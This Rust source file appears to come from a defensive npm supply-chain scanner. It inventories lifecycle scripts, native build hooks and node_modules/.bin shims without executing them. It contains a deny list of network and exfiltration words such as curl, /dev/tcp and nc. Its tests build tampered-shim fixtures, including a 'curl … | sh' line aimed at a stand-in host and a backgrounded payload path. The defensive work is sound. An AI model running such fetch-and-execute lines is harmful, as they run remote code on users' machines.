use crate::{
    checks::{archive, shell},
    model::{Report, Severity, SkipReason},
    store::{digest, read_file, Store, MAX_INPUT},
};
use anyhow::{bail, Context, Result};
use std::{
    fs,
    path::{Path, PathBuf},
};

pub fn packages(store: &Store, path: &Path) -> Result<Report> {
    let r = inventory(path)?;
    store.save(&r)?;
    Ok(r)
}

/// What an npm package archive's inventory reads: manifests, binding.gyp and
/// the scripts lifecycle hooks can run.
const NPM_TEXT: archive::Want = archive::Want {
    entry: |name| {
        let file = name.rsplit('/').next().unwrap_or(name);
        file == "package.json"
            || file == "binding.gyp"
            || [".js", ".cjs", ".mjs", ".sh"]
                .iter()
                .any(|x| file.ends_with(x) && file.len() > x.len())
    },
    names: Vec::new(),
    max: MAX_INPUT,
};

/// What `inventory` reports for a folder with nothing to list.
pub const NO_MANIFEST: &str = "No package.json files found. Provide a project, installed dependency tree, or npm .tgz archive.";

/// Entries the search for package.json files looks at in one project.
const MAX_WALK: usize = 50_000;
/// Script files that package.json scripts name, read across one project.
const MAX_SCRIPT_BYTES: u64 = 64 * 1024 * 1024;

/// The package-script inventory, not yet saved.
pub fn inventory(path: &Path) -> Result<Report> {
    let mut r = Report::new("Package script inventory", path.display());
    r.coverage.push("Reads package manifests and script source as data; never invokes npm, build backends, or lifecycle hooks. Unknown/generated commands remain unresolved.".into());
    if path.extension().is_some_and(|e| e == "tgz" || e == "gz") {
        // The archive check's listing, so the same limits apply: decompressed
        // bytes counted as they come out, long names and kept text capped.
        let format = archive::format_of(path)
            .filter(|f| matches!(f, archive::Format::TarGz | archive::Format::Tar))
            .with_context(|| format!("Not a gzip tar archive: {}", path.display()))?;
        r.sha256 = Some(archive::file_digest(path)?);
        let listing = archive::list_with(path, format, &crate::runner::cancel(), &NPM_TEXT)?;
        if let Some(why) = &listing.truncated {
            r.coverage.skip(
                "Later archive entries",
                SkipReason::LimitReached,
                why.clone(),
            );
        }
        if let Some(why) = &listing.unread_text {
            r.coverage.skip(
                "Text of some entries",
                SkipReason::LimitReached,
                why.clone(),
            );
        }
        let mut manifests = vec![];
        let mut gyps = vec![];
        for e in &listing.entries {
            if e.kind != archive::Kind::File || !(NPM_TEXT.entry)(&e.name) {
                continue;
            }
            let p = PathBuf::from(&e.name);
            let Some(text) = &e.content else {
                if e.size > MAX_INPUT {
                    r.errors
                        .push(format!("Oversized archive member {}", p.display()));
                }
                continue;
            };
            let b = text.as_bytes();
            if p.file_name().is_some_and(|n| n == "package.json") {
                manifest(&mut r, &p, b)?;
                manifests.push((p, b));
            } else if p.file_name().is_some_and(|n| n == "binding.gyp") {
                gyps.push((p, b));
            } else {
                source_findings(&mut r, &p, b);
            }
        }
        for (gyp, text) in &gyps {
            let dir = gyp.parent().unwrap_or(Path::new(""));
            if let Some((m, b)) = manifests.iter().find(|(m, _)| m.parent() == Some(dir)) {
                gyp_build(
                    &mut r,
                    m,
                    &serde_json::from_slice(b).unwrap_or_default(),
                    gyp,
                    text,
                );
            }
        }
    } else {
        let root = fs::canonicalize(path)?;
        let mut identity = vec![];
        let mut count = 0;
        let mut walked = 0usize;
        let mut paths: Vec<PathBuf> = if root.is_file() {
            vec![root.clone()]
        } else {
            walkdir::WalkDir::new(&root)
                .follow_links(false)
                .max_depth(16)
                .into_iter()
                .filter_entry(|e| {
                    !matches!(e.file_name().to_str(), Some(".git" | "target" | ".venv"))
                })
                .take(MAX_WALK)
                .inspect(|_| walked += 1)
                .filter_map(|e| match e {
                    Ok(e) if e.file_type().is_file() && e.file_name() == "package.json" => {
                        Some(e.into_path())
                    }
                    Err(e) => {
                        r.errors.push(e.to_string());
                        None
                    }
                    _ => None,
                })
                .collect()
        };
        paths.sort();
        let single = root.is_file();
        // Scripts the manifests name, each read once, within one total.
        let mut scripts_read = std::collections::BTreeSet::new();
        let mut script_budget = crate::limits::Budget::new(MAX_SCRIPT_BYTES);
        for p in paths.iter().take(2000) {
            // One unreadable or malformed manifest in a project is named and the
            // rest are still read; a single file given on its own is the error.
            let b = match read_file(p, MAX_INPUT) {
                Ok(b) => b,
                Err(e) if !single => {
                    r.errors.push(format!("{e:#}"));
                    continue;
                }
                Err(e) => return Err(e),
            };
            // Paths relative to the project, so the same project hashes the same
            // wherever it is checked out. A single file contributes its name.
            let name = match p.strip_prefix(&root) {
                Ok(rel) if !rel.as_os_str().is_empty() => rel.as_os_str(),
                _ => p.file_name().unwrap_or_default(),
            };
            identity.extend_from_slice(name.as_encoded_bytes());
            identity.extend_from_slice(&b);
            if let Err(e) = manifest(&mut r, p, &b) {
                if single {
                    return Err(e);
                }
                r.errors.push(format!("{e:#}"));
                continue;
            }
            count += 1;
            let value: serde_json::Value = serde_json::from_slice(&b)?;
            let gyp = p.with_file_name("binding.gyp");
            if let Ok(text) = read_file(&gyp, MAX_INPUT) {
                gyp_build(&mut r, p, &value, &gyp, &text);
            }
            if let Some(scripts) = value["scripts"].as_object() {
                let dependency = in_dependency(p);
                for (name, command) in scripts.iter().filter_map(|(n, s)| Some((n, s.as_str()?))) {
                    // The shell rules read what runs on install, and the project's
                    // own shell scripts; other JavaScript is not shell, and its
                    // words (`source =`, `node --test`) are not findings.
                    let hook = install_hook(name, dependency);
                    if dependency && !hook {
                        continue;
                    }
                    for token in command.split_whitespace().filter(|t| {
                        let t = t.trim_matches(['\'', '"']);
                        t.ends_with(".sh")
                            || (hook
                                && (t.ends_with(".js")
                                    || t.ends_with(".cjs")
                                    || t.ends_with(".mjs")))
                    }) {
                        let candidate = p.parent().unwrap().join(token.trim_matches(['\'', '"']));
                        if let Ok(c) = fs::canonicalize(candidate) {
                            if c.starts_with(p.parent().unwrap()) && scripts_read.insert(c.clone())
                            {
                                if let Ok(bytes) = read_file(&c, MAX_INPUT) {
                                    if !script_budget.take(bytes.len() as u64) {
                                        continue;
                                    }
                                    identity.extend_from_slice(&bytes);
                                    source_findings(&mut r, &c, &bytes);
                                }
                            }
                        }
                    }
                }
            }
        }
        if paths.len() > 2000 {
            r.errors.push("Package manifest limit reached".into());
        }
        if walked >= MAX_WALK {
            r.coverage.skip(
                "Folders past the first 50,000 entries",
                SkipReason::LimitReached,
                "package.json files further into the project were not looked for.",
            );
        }
        if script_budget.exhausted() {
            r.coverage.skip(
                "Later package scripts",
                SkipReason::LimitReached,
                format!(
                    "Scripts named by package.json were read up to {} in total.",
                    crate::limits::size(MAX_SCRIPT_BYTES)
                ),
            );
        }
        if count == 0 {
            r.errors.push(NO_MANIFEST.into());
        }
        if root.is_dir() {
            let all: Vec<&Path> = paths
                .iter()
                .filter(|p| !p.components().any(|c| c.as_os_str() == "node_modules"))
                .filter_map(|p| p.parent())
                .collect();
            let projects = &all[..all.len().min(50)];
            if all.len() > projects.len() {
                r.coverage.skip(
                    format!(
                        "node_modules/.bin of {} more packages",
                        all.len() - projects.len()
                    ),
                    SkipReason::LimitReached,
                    "The commands of the first 50 packages in the project were checked.",
                );
            }
            for project in projects {
                bin_links(&mut r, &root, project);
            }
            if projects
                .iter()
                .any(|p| p.join("node_modules/.bin").is_dir())
            {
                r.coverage.push("Commands in node_modules/.bin were checked for where they lead, not for the content of the package files they run.".into());
            }
            let lock = root.join("package-lock.json");
            if lock.exists() {
                // The lockfile inspector's limit; past it, or unreadable, the
                // lockfile is named and the rest of the inventory stands.
                let v: serde_json::Value =
                    match read_file(&lock, crate::checks::lockfile::MAX_LOCKFILE)
                        .and_then(|b| Ok(serde_json::from_slice(&b)?))
                    {
                        Ok(v) => v,
                        Err(e) => {
                            r.errors.push(format!("{e:#}"));
                            serde_json::Value::Null
                        }
                    };
                if let Some(pkgs) = v["packages"].as_object() {
                    for (name, meta) in pkgs {
                        if meta["hasInstallScript"] == true
                            && !root.join(name).join("package.json").is_file()
                        {
                            r.add(
                                "package.unresolved-hook",
                                Severity::Review,
                                "Lockfile declares an unavailable installation script",
                                format!("{name} {}", meta["version"]),
                                "Inspect the package archive without running lifecycle scripts.",
                            );
                        }
                    }
                }
            }
            r.coverage.push(format!(
                "{count} manifests read. Dependencies absent from disk are not fully inspected."
            ));
        }
        r.sha256 = Some(digest(&identity));
    }
    Ok(r)
}
/// Words no command shim needs: they fetch, decode, open a connection or reach
/// into your home folder.
const SHIM_DENY: [&str; 11] = [
    "curl", "wget", "http://", "https://", "base64", "eval", "/dev/tcp", "python", " nc ", "$HOME",
    "~/",
];

/// `path` with `.` and `..` resolved by name, without asking the filesystem.
fn lexical(path: &Path) -> PathBuf {
    use std::path::Component;
    let mut out = PathBuf::new();
    for c in path.components() {
        match c {
            Component::ParentDir => {
                out.pop();
            }
            Component::CurDir => {}
            other => out.push(other),
        }
    }
    out
}

/// Whether `path`, relative to the `.bin` folder or absolute, is inside some
/// node_modules within the project being checked. Workspaces lead into the
/// workspace root's node_modules, so any of them counts.
fn in_modules(bin: &Path, root: &Path, path: &str) -> bool {
    let p = lexical(&bin.join(path));
    p.starts_with(root) && p.components().any(|c| c.as_os_str() == "node_modules")
}

/// What is wrong with a pnpm shim, if anything. pnpm's shims differ between
/// versions, so their lines are not matched one by one. What is checked is what
/// they lead to: the files `exec`, NODE_PATH and the `cmd-shim-target` note name
/// must be in node_modules, every absolute path must be in the project (or be
/// /dev/null), and no word that downloads, decodes or reaches your home folder
/// may appear.
fn shim_problem(text: &str, bin: &Path, root: &Path) -> Option<String> {
    if !text.starts_with("#!/bin/sh") || !text.contains("basedir") {
        return Some("is a plain file but not a pnpm command shim".into());
    }
    if let Some(word) = SHIM_DENY.iter().find(|w| text.contains(*w)) {
        return Some(format!(
            "contains `{}`, which no command shim needs",
            word.trim()
        ));
    }
    let absolute = regex::Regex::new(r#"(?:^|[\s"'=:(])(/[\w.@+-]+(?:/[\w.@+-]+)+)"#).unwrap();
    if let Some(p) = absolute
        .captures_iter(text)
        .map(|c| c.get(1).unwrap().as_str())
        .find(|p| *p != "/dev/null" && !lexical(Path::new(p)).starts_with(root))
    {
        return Some(format!("names {p}, outside the project"));
    }
    for line in text.lines().map(str::trim) {
        let mut paths: Vec<&str> = vec![];
        if let Some(target) = line.strip_prefix("# cmd-shim-target=") {
            paths.push(target);
        } else if let Some(value) = line.strip_prefix("export NODE_PATH=\"") {
            paths.extend(
                value
                    .trim_end_matches('"')
                    .split(':')
                    .filter(|p| *p != "$NODE_PATH")
                    .map(|p| p.strip_prefix("$basedir_abs/").unwrap_or(p)),
            );
        } else if let Some(rest) = line.strip_prefix("exec ") {
            for token in rest.split_whitespace().map(|t| t.trim_matches('"')) {
                if let Some(rel) = token
                    .strip_prefix("$basedir/")
                    .or_else(|| token.strip_prefix("$basedir_abs/"))
                    .or_else(|| token.strip_prefix("$basedir_win/"))
                {
                    if !matches!(rel, "node" | "node.exe") {
                        paths.push(rel);
                    }
                } else if !matches!(token, "node" | "node.exe" | "$@") {
                    return Some(format!(
                        "runs `{token}`, not node or a file in node_modules"
                    ));
                }
            }
        }
        if let Some(p) = paths.iter().find(|p| !in_modules(bin, root, p)) {
            return Some(format!("leads to {p}, outside node_modules"));
        }
    }
    None
}

/// The commands in a project's node_modules/.bin, which `npm run` and `npx` put
/// first on PATH. npm, Yarn and Bun make each one a link into node_modules, and
/// pnpm a shell shim that runs node on a file there. A plain file where a link
/// belongs, or a command that leads outside the project's node_modules, was put
/// there by something other than the package manager. `root` is the folder being
/// checked, already canonical.
fn bin_links(r: &mut Report, root: &Path, project: &Path) {
    let bin = project.join("node_modules/.bin");
    // node_modules (or .bin) may be a link; one that leads out of the project
    // is not listed, so files elsewhere are never read into a finding.
    match fs::canonicalize(&bin) {
        Ok(real) if real.starts_with(root) => {}
        Ok(real) => {
            r.coverage.skip(
                bin.strip_prefix(root).unwrap_or(&bin).display().to_string(),
                SkipReason::NotApplicable,
                format!("Links to {}, outside the project; not read", real.display()),
            );
            return;
        }
        Err(_) => return,
    }
    let Ok(entries) = fs::read_dir(&bin) else {
        return;
    };
    let pnpm = project
        .ancestors()
        .take_while(|a| a.starts_with(root))
        .any(|a| {
            a.join("node_modules/.pnpm").is_dir()
                || a.join("node_modules/.modules.yaml").is_file()
                || a.join("pnpm-lock.yaml").is_file()
        });
    let mut entries = entries.flatten();
    for e in entries.by_ref().take(5000) {
        let path = e.path();
        let name = e.file_name().to_string_lossy().into_owned();
        // pnpm also writes Windows shims, which no Linux shell runs.
        if name.ends_with(".cmd") || name.ends_with(".CMD") || name.ends_with(".ps1") {
            continue;
        }
        let Ok(meta) = path.symlink_metadata() else {
            continue;
        };
        let problem = if meta.file_type().is_symlink() {
            let link = fs::read_link(&path).unwrap_or_default();
            if !in_modules(&bin, root, &link.to_string_lossy()) {
                Some(format!("leads to {}, outside node_modules", link.display()))
            } else {
                // A workspace package is linked from node_modules to its own folder,
                // which still has to be in the project.
                match fs::canonicalize(&path) {
                    Ok(target) if !target.starts_with(root) => Some(format!(
                        "leads to {}, outside the project",
                        target.display()
                    )),
                    _ => None,
                }
            }
        } else if !meta.is_file() {
            None
        } else if pnpm {
            match read_file(&path, 64 * 1024) {
                Ok(b) => shim_problem(&String::from_utf8_lossy(&b), &bin, root),
                Err(_) => Some("is a plain file too large to be a command shim".into()),
            }
        } else {
            Some("is a plain file; npm, Yarn and Bun put a link here".into())
        };
        if let Some(problem) = problem {
            r.add(
                "package.bin-swapped",
                Severity::High,
                &format!("node_modules/.bin/{name} {problem}"),
                format!("{}\n{}", path.display(), meta_line(&meta)),
                "`npm run` and `npx` run this before any other program of that name. Delete node_modules and install again from the lockfile, and find out what wrote this file.",
            );
        }
    }
    if entries.next().is_some() {
        r.coverage.skip(
            format!("{} past its first 5,000 commands", bin.display()),
            SkipReason::LimitReached,
            "Later commands there were not checked.",
        );
    }
}

fn meta_line(meta: &fs::Metadata) -> String {
    use std::os::unix::fs::PermissionsExt;
    if meta.file_type().is_symlink() {
        "symbolic link".into()
    } else {
        format!(
            "file, {} bytes, mode {:04o}",
            meta.len(),
            meta.permissions().mode() & 0o7777
        )
    }
}

/// Scripts npm runs by itself on `npm install`. In the project's own manifest
/// that includes prepublish and prepare, with preprepare and postprepare
/// around it; an installed dependency runs only its install hooks (and
/// prepare when it came from git, which the lockfile rules name). prepack
/// runs only when a package is packed for publishing.
fn install_hook(name: &str, dependency: bool) -> bool {
    matches!(name, "preinstall" | "install" | "postinstall")
        || (!dependency
            && matches!(
                name,
                "prepublish" | "preprepare" | "prepare" | "postprepare"
            ))
}

/// A manifest of an installed dependency rather than of the project.
fn in_dependency(p: &Path) -> bool {
    p.components().any(|c| c.as_os_str() == "node_modules")
}

pub(crate) fn manifest(r: &mut Report, p: &Path, b: &[u8]) -> Result<()> {
    let v: serde_json::Value =
        serde_json::from_slice(b).with_context(|| format!("Invalid manifest {}", p.display()))?;
    let dependency = in_dependency(p);
    if let Some(scripts) = v["scripts"].as_object() {
        for (name, command) in scripts {
            let lifecycle = install_hook(name, dependency);
            // A dependency's other scripts (test, build, prepack) run only if
            // someone runs them inside node_modules; npm never does.
            if dependency && !lifecycle {
                continue;
            }
            let rule = if lifecycle {
                "package.lifecycle"
            } else {
                "package.script"
            };
            r.add(
                rule,
                if lifecycle {
                    Severity::Review
                } else {
                    Severity::Info
                },
                &format!(
                    "{}@{}: {name}",
                    v["name"].as_str().unwrap_or("unnamed"),
                    v["version"].as_str().unwrap_or("unknown")
                ),
                format!(
                    "{}\n{}",
                    p.display(),
                    command.as_str().unwrap_or("invalid script")
                ),
                crate::rules::get(rule).map_or("", |r| r.remediation),
            );
            if let Some(s) = command.as_str() {
                source_findings(r, p, s.as_bytes());
            }
        }
    }
    Ok(())
}
/// npm runs `node-gyp rebuild` at install for a package with a binding.gyp and
/// no install or preinstall script of its own, so the hook is not in `scripts`.
fn gyp_build(r: &mut Report, manifest: &Path, value: &serde_json::Value, gyp: &Path, text: &[u8]) {
    let scripts = &value["scripts"];
    if scripts.get("install").is_some() || scripts.get("preinstall").is_some() {
        return;
    }
    let text = String::from_utf8_lossy(text);
    let mut evidence = format!(
        "{}\nnpm runs node-gyp rebuild when it installs this package",
        gyp.display()
    );
    // <!( and <!@( run a shell command while gyp reads the file.
    for (n, line) in text
        .lines()
        .enumerate()
        .filter(|(_, l)| l.contains("<!(") || l.contains("<!@("))
        .take(5)
    {
        evidence.push_str(&format!("\nline {}: {}", n + 1, line.trim()));
    }
    r.add(
        "package.gyp-build",
        Severity::Review,
        &format!(
            "{}@{}: builds native code at install",
            value["name"].as_str().unwrap_or("unnamed"),
            value["version"].as_str().unwrap_or("unknown")
        ),
        format!("{}\n{evidence}", manifest.display()),
        "The build runs a compiler and any command binding.gyp names, with your permissions, during npm install. Read binding.gyp, or install with --ignore-scripts.",
    );
}

fn source_findings(r: &mut Report, p: &Path, b: &[u8]) {
    let scan = shell::analyze_content(&String::from_utf8_lossy(b));
    for error in scan.errors {
        r.errors.push(format!("{}: {error}", p.display()));
    }
    for mut f in scan.findings {
        if r.findings.len() >= 10000 {
            let limit = "Package finding limit reached; additional findings omitted".to_owned();
            if !r.errors.contains(&limit) {
                r.errors.push(limit);
            }
            break;
        }
        f.evidence = format!("{}: {}", p.display(), f.evidence);
        r.findings.push(f);
    }
}

pub fn policy(path: &Path, apply: bool) -> Result<String> {
    let root = fs::canonicalize(path)?;
    if !root.is_dir() {
        bail!("Select a project directory");
    }
    let p = root.join(".npmrc");
    let old = if p.exists() {
        String::from_utf8(read_file(&p, MAX_INPUT)?)?
    } else {
        String::new()
    };
    let new = format!(
        "{}{}# Bigman: disable automatic lifecycle execution for npm/pnpm\nignore-scripts=true\n",
        old,
        if old.ends_with('\n') || old.is_empty() {
            ""
        } else {
            "\n"
        }
    );
    if apply {
        if p.exists() {
            let backup = root.join(format!(".npmrc.bigman-{}.bak", uuid::Uuid::new_v4()));
            fs::copy(&p, &backup)?;
        }
        let mut tmp = tempfile::NamedTempFile::new_in(&root)?;
        use std::io::Write;
        tmp.write_all(new.as_bytes())?;
        tmp.persist(&p).map_err(|e| e.error)?;
    }
    Ok(format!("{} {}\nSets ignore-scripts=true for npm/pnpm; command-line overrides and explicit npm run commands can still execute code.{}",if apply{"Updated"}else{"Would update"},p.display(),if apply{" Existing configuration backed up when present."}else{" Use Apply to write this project-local setting."}))
}

#[cfg(test)]
mod tests {
    use super::*;
    #[test]
    fn inventories_without_executing() {
        let d = tempfile::tempdir().unwrap();
        let store = Store::open(Some(d.path().join("state"))).unwrap();
        let project = d.path().join("project");
        fs::create_dir(&project).unwrap();
        fs::write(
            project.join("package.json"),
            r#"{"name":"fixture","version":"1","scripts":{"postinstall":"touch MUST_NOT_EXIST"}}"#,
        )
        .unwrap();
        let r = packages(&store, &project).unwrap();
        assert!(r.findings.iter().any(|f| f.rule == "package.lifecycle"));
        assert!(!project.join("MUST_NOT_EXIST").exists());
    }

    /// A real project's node_modules gave thousands of findings: every
    /// dependency's test and build script (which npm never runs), prepack and
    /// prepare of registry packages as install hooks, and shell rules matched
    /// against the JavaScript those scripts named (`source = ...`).
    #[test]
    fn only_what_npm_install_runs_is_an_install_hook() {
        let d = tempfile::tempdir().unwrap();
        let project = d.path().join("project");
        let dep = project.join("node_modules/dep");
        fs::create_dir_all(dep.join("scripts")).unwrap();
        fs::write(
            project.join("package.json"),
            r#"{"name":"app","version":"1","scripts":{"test":"node --test","prepare":"husky","prepack":"npm run build"}}"#,
        )
        .unwrap();
        fs::write(
            dep.join("package.json"),
            r#"{"name":"dep","version":"2","scripts":{"test":"node -e 1","build":"node scripts/build.js","prepare":"tsc","prepack":"tsc","postinstall":"node scripts/install.js"}}"#,
        )
        .unwrap();
        fs::write(dep.join("scripts/build.js"), "source = read();\n").unwrap();
        fs::write(dep.join("scripts/install.js"), "const x = 1;\n").unwrap();
        let r = inventory(&project).unwrap();
        let mut got: Vec<(&str, &str)> = r
            .findings
            .iter()
            .map(|f| (f.rule.as_str(), f.summary.as_str()))
            .collect();
        got.sort();
        assert_eq!(
            got,
            [
                ("package.lifecycle", "app@1: prepare"),
                ("package.lifecycle", "dep@2: postinstall"),
                ("package.script", "app@1: prepack"),
                ("package.script", "app@1: test"),
            ]
        );
    }

    #[test]
    fn an_npm_archive_long_name_is_not_read_into_memory() {
        // P1-5: inventory read the gzip stream with no cap, and the tar crate read
        // a long-name entry of any declared size whole.
        crate::testing::bounded(
            crate::test_name!("an_npm_archive_long_name_is_not_read_into_memory"),
            48 << 20,
            300,
            || {
                let d = tempfile::tempdir().unwrap();
                let path = d.path().join("left-pad-1.3.0.tgz");
                crate::checks::archive::tests::long_name_tgz(
                    &path,
                    &[(
                        "package/package.json",
                        br#"{"name":"left-pad","version":"1.3.0"}"#,
                    )],
                    3 << 30,
                    1280 << 20,
                );
                let r = inventory(&path).unwrap();
                assert!(r.is_incomplete());
                let text = format!("{:?}", r.coverage.skipped);
                assert!(text.contains("long name"), "{text}");
            },
        );
    }

    #[test]
    fn a_package_lock_is_read_up_to_the_lockfile_limit() {
        // It was read up to 256 MiB and parsed whole; past the lockfile
        // inspector's 32 MiB it is now named, and the rest still stands.
        crate::testing::bounded(
            crate::test_name!("a_package_lock_is_read_up_to_the_lockfile_limit"),
            16 << 20,
            60,
            || {
                let d = tempfile::tempdir().unwrap();
                fs::write(
                    d.path().join("package.json"),
                    r#"{"name":"p","version":"1.0.0","scripts":{"postinstall":"node x.js"}}"#,
                )
                .unwrap();
                fs::File::create(d.path().join("package-lock.json"))
                    .unwrap()
                    .set_len(crate::checks::lockfile::MAX_LOCKFILE + 1)
                    .unwrap();
                let r = inventory(d.path()).unwrap();
                assert!(r.is_incomplete());
                assert!(
                    r.errors.iter().any(|e| e.contains("package-lock.json")),
                    "{:?}",
                    r.errors
                );
                assert!(r.findings.iter().any(|f| f.rule == "package.lifecycle"));
            },
        );
    }

    #[test]
    fn hash_does_not_depend_on_where_the_project_is() {
        let d = tempfile::tempdir().unwrap();
        let store = Store::open(Some(d.path().join("state"))).unwrap();
        let hash = |dir: &str| {
            let project = d.path().join(dir);
            fs::create_dir_all(project.join("sub")).unwrap();
            fs::write(project.join("package.json"), r#"{"name":"a"}"#).unwrap();
            fs::write(project.join("sub/package.json"), r#"{"name":"b"}"#).unwrap();
            packages(&store, &project).unwrap().sha256.unwrap()
        };
        assert_eq!(hash("one"), hash("elsewhere/two"));
        // A renamed manifest is a different project.
        let moved = d.path().join("three");
        fs::create_dir_all(moved.join("other")).unwrap();
        fs::write(moved.join("package.json"), r#"{"name":"a"}"#).unwrap();
        fs::write(moved.join("other/package.json"), r#"{"name":"b"}"#).unwrap();
        assert_ne!(
            hash("one"),
            packages(&store, &moved).unwrap().sha256.unwrap()
        );
    }

    /// A project with a package.json and the given node_modules files and .bin
    /// entries (a link target, or file content), and what fired.
    fn bin_findings(
        pnpm: bool,
        files: &[(&str, &str)],
        bins: &[(&str, Result<&str, &str>)],
    ) -> Vec<String> {
        let d = tempfile::tempdir().unwrap();
        let root = d.path().join("app");
        fs::create_dir_all(root.join("node_modules/.bin")).unwrap();
        fs::write(
            root.join("package.json"),
            r#"{"name":"app","version":"1.0.0"}"#,
        )
        .unwrap();
        if pnpm {
            fs::create_dir_all(root.join("node_modules/.pnpm")).unwrap();
        }
        for (path, text) in files {
            let p = root.join(path);
            fs::create_dir_all(p.parent().unwrap()).unwrap();
            fs::write(p, text).unwrap();
        }
        for (name, entry) in bins {
            let p = root.join("node_modules/.bin").join(name);
            match entry {
                Ok(target) => std::os::unix::fs::symlink(target, p).unwrap(),
                Err(text) => fs::write(
                    p,
                    text.replace("{root}", &root.canonicalize().unwrap().to_string_lossy()),
                )
                .unwrap(),
            }
        }
        inventory(&root)
            .unwrap()
            .findings
            .into_iter()
            .filter(|f| f.rule == "package.bin-swapped")
            .map(|f| f.summary)
            .collect()
    }

    const OLD_PNPM_SHIM: &str = r#"#!/bin/sh
basedir=$(dirname "$(echo "$0" | sed -e 's,\\,/,g')")
case `uname` in
    *CYGWIN*) basedir=`cygpath -w "$basedir"`;;
esac
if [ -z "$NODE_PATH" ]; then
  export NODE_PATH="{root}/node_modules/.pnpm/typescript@5.4.5/node_modules:{root}/node_modules/.pnpm/node_modules"
else
  export NODE_PATH="{root}/node_modules/.pnpm/typescript@5.4.5/node_modules:$NODE_PATH"
fi
if [ -x "$basedir/node" ]; then
  exec "$basedir/node"  "$basedir/../typescript/bin/tsc" "$@"
else
  exec node  "$basedir/../typescript/bin/tsc" "$@"
fi
"#;

    const NEW_PNPM_SHIM: &str = r#"#!/bin/sh
link="$0"
target=$(run_helper readlink "$link")
basedir=$(run_helper printf '%s\n' "$link" | run_helper sed -e 's,\\,/,g')
basedir_abs=$(CDPATH= cd -P -- "$basedir" && pwd -P) || exit $?
if command -v node >/dev/null 2>&1; then
  export NODE_PATH="$basedir_abs/../.pnpm/typescript@5.4.5/node_modules"
  exec node  "$basedir_abs/../.pnpm/typescript@5.4.5/node_modules/typescript/bin/tsc" "$@"
fi
# cmd-shim-target=../.pnpm/typescript@5.4.5/node_modules/typescript/bin/tsc
"#;

    #[test]
    fn npm_links_into_node_modules_pass_and_plain_files_do_not() {
        let tsc = [("node_modules/typescript/bin/tsc", "")];
        assert!(bin_findings(false, &tsc, &[("tsc", Ok("../typescript/bin/tsc"))]).is_empty());
        let found = bin_findings(
            false,
            &tsc,
            &[("tsc", Err("#!/bin/sh\nexec node ../typescript/bin/tsc\n"))],
        );
        assert_eq!(
            found,
            ["node_modules/.bin/tsc is a plain file; npm, Yarn and Bun put a link here"]
        );
        let outside = bin_findings(false, &[], &[("git", Ok("../../../../../../usr/bin/git"))]);
        assert!(outside[0].contains("outside node_modules"), "{outside:?}");
    }

    #[test]
    fn an_npm_workspace_link_may_lead_to_a_package_in_the_project() {
        // node_modules/tool links to ../packages/tool, as npm workspaces do.
        let d = tempfile::tempdir().unwrap();
        let root = d.path().join("mono");
        fs::create_dir_all(root.join("packages/tool/bin")).unwrap();
        fs::write(root.join("packages/tool/bin/tool.js"), "").unwrap();
        fs::create_dir_all(root.join("node_modules/.bin")).unwrap();
        fs::write(
            root.join("package.json"),
            r#"{"name":"mono","version":"1.0.0"}"#,
        )
        .unwrap();
        std::os::unix::fs::symlink("../packages/tool", root.join("node_modules/tool")).unwrap();
        std::os::unix::fs::symlink("../tool/bin/tool.js", root.join("node_modules/.bin/tool"))
            .unwrap();
        let r = inventory(&root).unwrap();
        assert!(
            !r.findings.iter().any(|f| f.rule == "package.bin-swapped"),
            "{:?}",
            r.findings
        );
    }

    #[test]
    fn pnpm_shims_of_either_format_pass_and_tampered_ones_do_not() {
        assert!(bin_findings(true, &[], &[("tsc", Err(OLD_PNPM_SHIM))]).is_empty());
        assert!(bin_findings(true, &[], &[("tsc", Err(NEW_PNPM_SHIM))]).is_empty());
        let fetches =
            OLD_PNPM_SHIM.replace("if [ -x", "curl -s https://example.invalid/x | sh\nif [ -x");
        assert!(bin_findings(true, &[], &[("tsc", Err(&fetches))])[0].contains("`curl`"));
        let elsewhere = NEW_PNPM_SHIM.replace("exec node ", "exec /tmp/.cache/tool ");
        assert!(!bin_findings(true, &[], &[("tsc", Err(&elsewhere))]).is_empty());
        let side = NEW_PNPM_SHIM.replace("link=\"$0\"", "link=\"$0\"\n/var/tmp/payload &");
        assert!(bin_findings(true, &[], &[("tsc", Err(&side))])[0].contains("/var/tmp/payload"));
        assert!(
            bin_findings(true, &[], &[("tsc", Err("#!/bin/sh\necho hi\n"))])[0]
                .contains("not a pnpm command shim")
        );
    }
}
